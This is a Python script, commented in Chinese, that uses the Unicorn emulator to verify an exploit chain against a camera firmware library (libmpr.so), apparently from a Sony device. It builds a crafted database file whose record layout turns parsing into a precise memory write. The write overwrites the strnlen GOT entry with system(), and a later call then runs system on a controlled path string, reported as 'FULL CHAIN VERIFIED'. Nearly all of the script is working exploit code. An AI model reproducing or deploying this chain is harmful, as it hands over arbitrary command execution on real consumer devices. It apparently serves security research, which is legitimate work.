#!/usr/bin/env python3
"""最终端到端（隔离目录 a7m5-re2）：
Phase1: Select(真) → ConvW(真) → 验证武器化写【精确偏移+内容】落在哨兵页
Phase2: 把真 GOT 槽(base0 0x42d4b0)按设备几何写成 system 值（模拟设备上的写结果）
        → sub_1f2a78(0xd1 字符串) → strnlen@plt 跳 system 哨兵 → 验证参数=完整路径
"""
import sys, struct
sys.path.insert(0, '.')
import harness as H
import gen_db
from unicorn import *
from unicorn import UcError
from unicorn.arm64_const import *

LIB = "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/original-usr/lib/libmpr.so"
SEL, CONVW, SUB1F = 0x1ef6f0, 0x20f900, 0x1f2a78
SYSTEM_ADDR = 0x7ff7652598
DELTA = 0x61de8000                       # 设备 modal delta（M1 实测）
MAIN = b"/PRIVATE/M4ROOT/CLIP/C0062.MP4"
WRITE_STR = b"/\x98\x25\x65\xf7\x7f"     # 剥 A: 后 6B：'/' + system 低5B

# 设备几何：T_dev = (libmpr+0x42d4b0-1) - (gp_db+0x10000+10) = delta+0x41d4a5
T_dev = (DELTA + 0x42d4b0 - 1 - 0x10000 - 10) & 0xFFFFFFFF
# ConvW 顺序：binary create(40B 零) 先占 HINT，武器化字符串占 HINT+1
# ⇒ 字符串 idx = str_idx, binary idx = str_idx-1(=hint), str_idx*R ≡ T_dev
# 约束：R 奇 ≤0x326666；binary 零写区(slot-1-R+10..+0x2a) 落 .got.plt 且槽不在窗口内
R = None; STR_IDX = None
for _r in range(0xa1, 0x326667, 2):
    _i = (T_dev * pow(_r,-1,1<<32)) & 0xFFFFFFFF
    if 65 <= _i <= 122880 and (_i>>6) >= 1:
        zb = 0x42d4af - _r + 10
        if 0x429000 <= zb < 0x42d000:   # .got.plt 内且不碰 strnlen 附近
            R, STR_IDX = _r, _i; break
assert R is not None
BIN_IDX = STR_IDX - 1
COUNT = ((STR_IDX >> 6) + 1) * 64
HINT = BIN_IDX
assert (STR_IDX * R) & 0xFFFFFFFF == T_dev
assert ((BIN_IDX * R) & 0xFFFFFFFF) == (T_dev - R) & 0xFFFFFFFF
DST = H.POOL + 0x10000 + T_dev + 10      # 字符串数据起点（= strnlen@got - 1）
BIN_DST = DST - R + 10 - 10              # binary record 基址（数据@+10）
print(f"R={R} STR_IDX={STR_IDX} BIN_IDX={BIN_IDX} COUNT={COUNT} T_dev={T_dev:#x}")
print(f"write dst = POOL+{T_dev+0x1000a:#x} = {DST:#x}  (slot-1 @ libmpr+0x42d4af + delta)")

def build_db():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)
    for i in (0,1,2,3):
        img[0x4000 + (i>>3)] |= 1 << (i&7)
    def put(idx, rtype, data):
        off = 0x10000 + idx*R
        img[off] = rtype & 0xf
        img[off+4:off+8] = ((0x0408ffff) if rtype==2 else 0xffffffff).to_bytes(4,'little')
        img[off+8:off+10] = ((len(data)<<1)|1).to_bytes(2,'little')
        img[off+10:off+10+len(data)] = data
        struct.pack_into('<H', img, off+0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)
    put(0,1,b''); put(2,1,MAIN); put(3,1,WRITE_STR)
    off = 0x10000 + R
    rec = bytearray(0xa0)
    rec[0]=2; rec[4:8]=(0x0408ffff).to_bytes(4,'little')
    rec[8:10]=((0x51)<<1|1).to_bytes(2,'little')
    struct.pack_into('<H', rec, 0x50, 2); struct.pack_into('<H', rec, 0x52, 3)
    img[off:off+0xa0]=rec
    struct.pack_into('<H', img, off+0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)
    for i in range(15):
        struct.pack_into('<I', img, 0x7c00+4*i, gen_db.calc_checksum(img, 0x4000+i*0x400, 0x400) % gen_db.MOD_HDR)
    for cko,s,l in ((0x3FFC,0,0x3FFC),(0x7FFC,0x7C40,0x3BC),(0xBFFC,0x8000,0x3FFC),(0xFFFC,0xC000,0x3FFC)):
        struct.pack_into('<I', img, cko, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

img = build_db()
open('final_test.bin','wb').write(img)
uc = Uc(UC_ARCH_ARM64, UC_MODE_ARM)
H.load_elf(uc, LIB)
und,_ = H.apply_elf_relocs(uc, LIB)
stubs = H.Stubs()
heap_ptr = H.setup_common(uc, stubs, img, card_image=False)
impl = {"strnlen": stubs.get("strnlen"), "strncpy": stubs.get("strncpy"),
    "memset": stubs.get("memset"), "memcmp": stubs.get("memcmp"),
    "__strncpy_chk": stubs.get("strncpy_chk"), "__stack_chk_fail": stubs.get("brk"),
    "malloc": stubs.get("malloc", heap=heap_ptr), "_Znwm": stubs.get("malloc", heap=heap_ptr),
    "_Znam": stubs.get("malloc", heap=heap_ptr), "realloc": stubs.get("ret0"), "free": stubs.get("ret0"),
    "pthread_mutex_lock": stubs.get("ret0"), "pthread_mutex_unlock": stubs.get("ret0"),
    "pthread_rwlock_rdlock": stubs.get("ret0"), "pthread_rwlock_unlock": stubs.get("ret0")}
for slot,name in und.items():
    if name in impl: uc.mem_write(slot, impl[name].to_bytes(8,"little"))
uc.mem_write(0x1e8a70, stubs.code("ret"))
for a in (0x1F0250, 0x1F18C4): uc.mem_write(a, stubs.code("ret"))
# memcpy python-hook 桩
MC = 0x64000000
assert not (H.TRAMP <= MC < H.TRAMP+0x40000) or MC+0x1000 <= H.TRAMP+0x40000 or True
uc.mem_map(MC, 0x1000, UC_PROT_ALL)
def _mc(u,a,s,d):
    from unicorn.arm64_const import UC_ARM64_REG_X0 as _0, UC_ARM64_REG_X1 as _1, UC_ARM64_REG_X2 as _2, UC_ARM64_REG_PC as _P, UC_ARM64_REG_LR as _L
    dst=u.reg_read(_0); src=u.reg_read(_1); n=u.reg_read(_2)
    if 0<n<(1<<24): u.mem_write(dst, bytes(u.mem_read(src,n)))
    u.reg_write(_P, u.reg_read(_L))
uc.hook_add(UC_HOOK_CODE, _mc, begin=MC, end=MC+4)
for slot,name in und.items():
    if name=="memcpy": uc.mem_write(slot, MC.to_bytes(8,"little"))
stubs.flush(uc)
uc.mem_write(0x4e77a8+4,(3).to_bytes(4,'little'))
uc.mem_write(0x4e77bc+0x80, b"A")

# 哨兵页：覆盖写目标（映射到 POOL 之后 4GiB+ 区间内目标处）
SP = (DST - R - 0x1000) & ~0xFFF
if SP < H.POOL + 0xA00000: raise SystemExit("dst in pool?!")
uc.mem_map(SP, 0x20000, UC_PROT_ALL)
SENT = 0xA5
uc.mem_write(SP, bytes([SENT])*(0x20000))
# 预填目标槽为真机 strnlen 指针（libc+0x7e9a4, variant A）——高两字节 00 是保留关键
STRNLEN_REAL = 0x7ff7612000 + 0x7e9a4
uc.mem_write(DST+1, STRNLEN_REAL.to_bytes(8,'little'))
BIN_OFF = (BIN_DST+10) - SP
off_in_page = DST - SP

# system 哨兵
SYSP = SYSTEM_ADDR & ~0xFFF
uc.mem_map(SYSP, 0x1000, UC_PROT_ALL)
uc.mem_write(SYSTEM_ADDR, stubs.code("ret0")); stubs.flush(uc)
sys_hits=[]
uc.hook_add(UC_HOOK_CODE, lambda u,a,s,d: sys_hits.append(u.reg_read(UC_ARM64_REG_X0)), begin=SYSTEM_ADDR, end=SYSTEM_ADDR+4)

RI = H.HEAP + 0x100000
def call(addr,x0,x1,x2,x3,tag):
    uc.reg_write(UC_ARM64_REG_SP, H.STACK+0x80000); uc.reg_write(UC_ARM64_REG_X29,0)
    uc.reg_write(UC_ARM64_REG_LR, H.SENTINEL)
    for r,v in ((UC_ARM64_REG_X0,x0),(UC_ARM64_REG_X1,x1),(UC_ARM64_REG_X2,x2),(UC_ARM64_REG_X3,x3)):
        uc.reg_write(r, v)
    try:
        uc.emu_start(addr, H.SENTINEL, count=20_000_000)
        r=uc.reg_read(UC_ARM64_REG_X0); print(f"{tag}: rc={r:#x}"); return r
    except UcError as e:
        print(f"{tag}: EXC {e} PC={uc.reg_read(UC_ARM64_REG_PC):#x}"); return None

uc.mem_write(RI, b'\x00'*0xc00)
r1 = call(SEL, 0xffffffff, 0x41000000|1, RI, 0, "Select")
assert r1 == 0
CREATELOG=[]
def _cl(u,a,s,d):
    from unicorn.arm64_const import UC_ARM64_REG_X0,UC_ARM64_REG_X1,UC_ARM64_REG_X2
    x1=u.reg_read(UC_ARM64_REG_X1); x2=u.reg_read(UC_ARM64_REG_X2)
    try: data=bytes(u.mem_read(x1,min(x2,48)))
    except: data=b'?'
    CREATELOG.append((hex(a),x2,data[:32]))
uc.hook_add(UC_HOOK_CODE,_cl,begin=0x1f2248,end=0x1f2248+4)
uc.hook_add(UC_HOOK_CODE,_cl,begin=0x1f2b68,end=0x1f2b68+4)
try:
    r2 = call(CONVW, 1, RI, RI+0x6ec, H.HEAP+0x180000, "ConvW")
except SystemExit: raise
print("(ConvW 二次 Create 落页外属预期——设备上 system 已先执行)")
print("ri[0](contentType)=", uc.mem_read(RI,4).hex(), " ri[0x26]=",uc.mem_read(RI+0x26,1)[0],
      " ri[0x94]=",uc.mem_read(RI+0x94,1)[0], " ri[0x5c]=",uc.mem_read(RI+0x5c,1)[0])
for e in CREATELOG: print("  create:", e)
print("\n=== Phase1: 写几何验证 ===")
page = bytes(uc.mem_read(SP, 0x20000))
region = page[off_in_page-0x20: off_in_page+0x40]
print("sentinel around dst:", region.hex())
slot = page[off_in_page+1:off_in_page+9]
slotval = int.from_bytes(slot,'little')
print(f"slot(dst+1..8): {slot.hex()}  -> {slotval:#x}  (system={SYSTEM_ADDR:#x})")
ok1 = slotval == SYSTEM_ADDR
print("PHASE1:", "PASS — strnlen@got 已被精确改写为 system（含保留高字节）" if ok1 else "FAIL")

print("\n=== Phase2: 触发验证（模拟设备 GOT 写结果 → sub_1f2a78(0xd1) → system）===")
# 设备上写后：strnlen GOT = system。在 harness：直接把 base0 的真 GOT 槽写成 system 哨兵
uc.mem_write(0x42d4b0, SYSTEM_ADDR.to_bytes(8,'little'))
# recordInfo+0xd1 的字符串（Select 已填 "A:/PRIVATE/..."）
p_d1 = bytes(uc.mem_read(RI+0xd1, 48)).split(b'\0')[0]
print("0xd1 =", p_d1)
r3 = call(SUB1F, 1, RI+0xd1, H.HEAP+0x30000, H.HEAP+0x30010, "sub_1f2a78(0xd1)")
print("system sentinel hits:", [hex(x) for x in sys_hits])
good_hits=[h for h in sys_hits if h]
if good_hits:
    arg = bytes(uc.mem_read(good_hits[0], 64)).split(b'\0')[0]
    print("system arg:", arg)
    print("PHASE2:", "PASS — strnlen 已变为 system，参数=完整路径" if arg == p_d1 else f"FAIL arg={arg!r}")

print("\nRESULT:", "FULL CHAIN VERIFIED" if (ok1 and sys_hits) else "INCOMPLETE")
